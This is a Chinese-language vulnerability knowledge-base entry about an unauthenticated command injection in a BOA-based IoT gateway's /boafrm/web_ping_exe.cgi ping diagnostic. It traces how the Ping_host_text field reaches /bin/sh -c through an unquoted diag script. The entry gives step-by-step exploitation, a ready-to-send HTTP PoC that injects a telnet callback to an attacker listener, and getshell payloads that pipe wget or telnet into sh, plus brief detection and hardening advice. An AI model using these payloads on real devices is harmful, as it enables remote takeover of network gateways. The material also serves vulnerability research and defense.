---
id: iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection
title: 网关 BOA /boafrm/web_ping_exe.cgi 无授权诊断 ping 命令注入：boaGetVar 取 Ping_host_text 等参数 strcat 到 "/usr/bin/diag ping " 后 execv("/bin/sh","-c")，diag 脚本 Ping() 未加引号拼接 ping 命令
type: scenario
domain: iot
path: iot
technique: gateway-boa-web-ping-exe-cgi-diag-ping-command-injection
tags:
- iot
- gateway
- boa
- command-injection
- ping
- diag
- execv
- unauth
- rce
- shell-script
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:28:54+08:00'
  notes: '已对照原文与14张图片核对：/boafrm/web_ping_exe.cgi 未授权→loc_BCAD8 boaGetVar 取 Ping_host_text 等→strcat 到 /usr/bin/diag ping →execv(/bin/sh,-c)→diag 脚本 Ping() 未引号拼接；PoC（Ping_host_text=;telnet+192.168.1.56+4444;、响应 [SUCCESS]、Server: Boa/0.93.15）与图06一致。'
url: /docs/iot/iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection/
draft: false
kb_aliases:
- web_ping_exe.cgi 命令注入
- boaGetVar Ping_host_text
- 网关 ping 诊断命令注入
- /usr/bin/diag ping 命令注入
- boa execv /bin/sh -c 命令注入
- web_tracer_exe.cgi 命令注入
- 网关未授权诊断接口 RCE
---

## 一句话结论

某网关设备基于 BOA 二次开发的 HTTP 服务在 `/boafrm/web_ping_exe.cgi`（traceroute 接口为 `web_tracer_exe.cgi`）处理网络诊断请求时未做游客访问控制：HTTP 主程序 `loc_BCAD8` 用 `boaGetVar` 取出 `Ping_host_text`、`Ping_interface_select`、`Ping_ip_version_select`、`Ping_repetition_Number_text` 等表单参数，把 `Ping_host_text` 等经 `strcat` 拼到静态前缀 `"/usr/bin/diag ping "` 之后，构造好 `-c` 参数后以 `execv("/bin/sh", argv)` 执行；`/usr/bin/diag` 是 shell 脚本，ping 分支 `Ping()` 把 `destination`、`traceroutewan` 等变量**不加引号**写进 `ping -c ${repeatnum} ${destination} -I ${traceroutewan} > ${RESULT_FILE}`，任何 shell 元字符（如 `;`）都能注入任意命令，未授权即可 RCE。HTTP 响应体为 `["SUCCESS"]`（Server: Boa/0.93.15）。

## 原理

- **入口与取参**：请求 `/boafrm/web_ping_exe.cgi` 进入 `loc_BCAD8`，`boaGetVar()` 依次读 `Ping_interface_select`、`Ping_ip_version_select`、`Ping_host_text`、`Ping_repetition_Number_text`（对应页面 ping 表单的下拉框与文本框）。
- **拼接与执行**：代码取出常量字符串 `"/usr/bin/diag ping "`（IDA 中 aUsrBinDiagPing），`strcat` 把请求数据接在其后；随后把 `"-c"`（aC）与 `"/bin/sh"`（aBinSh）装入 argv，`BL execv`。最终等价于 `/bin/sh -c "/usr/bin/diag ping " + data`。
- **无过滤**：从 `boaGetVar` 到 `execv` 的路径上没有对请求数据做任何清洗/转义，请求数据原样成为 `-c` 命令串的一部分。
- **diag 脚本未引号拼接**：`/usr/bin/diag` 是 shell 脚本：`case "$diag_command" in "ping" ) Ping $diag_dst $diag_wan $diag_ipversion $ping_repeat;; "traceroute" ) Traceroute $diag_dst $diag_wan $diag_ipversion ;; "tracerouteu" ) Tracerouteu $diag_dst $diag_wan $diag_ipversion ;; *) show_usage ;; esac`；`Ping()` 中 `local destination="${1}" traceroutewan="$2"`、`local ipversion="${3}"`、`local repeatnum="${4}"`，随后 `ping -c ${repeatnum} ${destination} -I ${traceroutewan} > ${RESULT_FILE} 2>&1`（ipv4 分支）。变量展开未加引号 → word splitting 与 shell 元字符生效，`;` 等多语句分隔符可直接追加命令。
- **回显与结果**：脚本把结果写到 `RESULT_FILE="/tmp/diag-result"`；主程序执行后 `boaWrite` 返回 `[1"SUCCESS"]`。命令执行本身靠外带确认（设备回连到攻击者 nc）。
- **未授权**：设备没有游客访问控制，直接 POST 即可触达该 CGI。
- **后续修复**：厂商两轮修复（`strtok_r` 按 `;` 切分、网页 JS 过滤 `& | ; \`）均被绕过，见关联卡。

## 触发条件

- 目标为该 BOA 二次开发网关固件，开放 `/boafrm/web_ping_exe.cgi`、`/boafrm/web_tracer_exe.cgi` 等诊断 CGI（未登录可达）。
- `Ping_host_text`（或 `Tracert_host_text` 等）参数被拼入 `/usr/bin/diag …` 命令行。
- `/usr/bin/diag` 脚本 `Ping()`/`Traceroute()` 对参数未加引号。
- 设备有 `/bin/sh` 与 busybox telnet/nc/wget 等基础工具（用于外带）。

## 利用步骤

1. 访问设备 Web 管理页的「网络诊断 / ping」功能，抓 POST `/boafrm/web_ping_exe.cgi` 请求，记录字段名（`mode_name=web_ping_exe`、`nonedata`、`mode=save`、`Ping_interface_select`、`Ping_ip_version_select`、`Ping_host_text`、`Ping_repetition_Number_text`、`default_flag=1`）。
2. 反汇编/静态确认 `boaGetVar` → `"/usr/bin/diag ping "` + data → `execv("/bin/sh", "-c", …)`，且 diag 脚本未引号拼接。
3. 本地起 `nc -lvp 4444`。
4. 将 `Ping_host_text` 改为 `;telnet 192.168.1.56 4444;`（空格用 `+`），POST 后设备执行 `telnet` 回连攻击者，nc 收到 `connect to [192.168.1.56] from [UNKNOWN] (192.168.1.1) …`，确认命令执行。
5. 换任意命令（如 `;wget http://…/s|sh;` 或 `;telnet … | /bin/sh;`）即可 getshell。

## PoC

```http
POST /boafrm/web_ping_exe.cgi HTTP/1.1
Host: 192.168.1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 201

mode_name=web_ping_exe&nonedata=<随机数>&mode=save&Ping_interface_select=none&Ping_ip_version_select=ipv4&Ping_host_text=;telnet+192.168.1.56+4444;&Ping_repetition_Number_text=1&default_flag=1
```

响应：`HTTP/1.0 200 OK`、`Server: Boa/0.93.15`、body `["SUCCESS"]`；同时 `nc -lvp 4444` 收到设备回连。

## 变体与关联

- 修复绕过（同设备）：[[iot-gateway-diag-cmd-injection-fix-bypass-separator-backtick-cmdsub]]（`strtok_r` 只切 `;` → `||` 绕过；JS 过滤 `& | ; \` → 反引号/`$()` 绕过）；同设备的硬编码后门账号：[[iot-gateway-restricted-page-query-param-hardcoded-backdoor-account]]。
- 同族 IoT 诊断 ping/traceroute 命令注入：[[iot-gpon-diag-form-ping-dest-host-command-injection-wget]]、[[iot-dlink-dir820l-ping-ccp-ping-addr-command-injection]]、[[iot-dlink-dir823g-cve-2019-7297-hnap-getnetworktomographyresult-address-ping-command-injection]]、[[iot-tplink-tl-wr841n-traceroute-diag-host-command-injection-cve-2020-35576]]、[[iot-genieacs-cve-2021-46704-ping-host-command-injection]]。
- BOA goform/boafrm 命令注入同族：[[iot-totolink-boafrm-formsyscmd-syscmd-command-injection]]、[[iot-dlink-dir619l-dir605l-cve-2018-20057-boa-formsyscmd-syscmd-command-injection]]、[[iot-firmware-boa-pin-command-injection]]。
- 变体：traceroute/tracerouteu 分支同样未引号；参数名与 CGI 路径随固件不同。

## 检测与防御

- 检测：POST `/boafrm/web_ping_exe.cgi`、`/boafrm/web_tracer_exe.cgi` 的表单字段出现 `;`、`|`、`&`、反引号、`$(`、`$`、空格（`+`）等 shell 元字符；设备向外发起 4444/80 等异常回连；`/tmp/diag-result` 被频繁写入。
- 防御：诊断 CGI 做参数白名单（只接受合法 IP/域名/数字）；shell 脚本变量全部加引号（`"${destination}"`）并用 `--` 终止选项；不要经 `/bin/sh -c` 拼接，改用参数数组；增加登录鉴权与 CSRF 校验；限制设备出站、移除不必要的 telnet/nc 等工具。
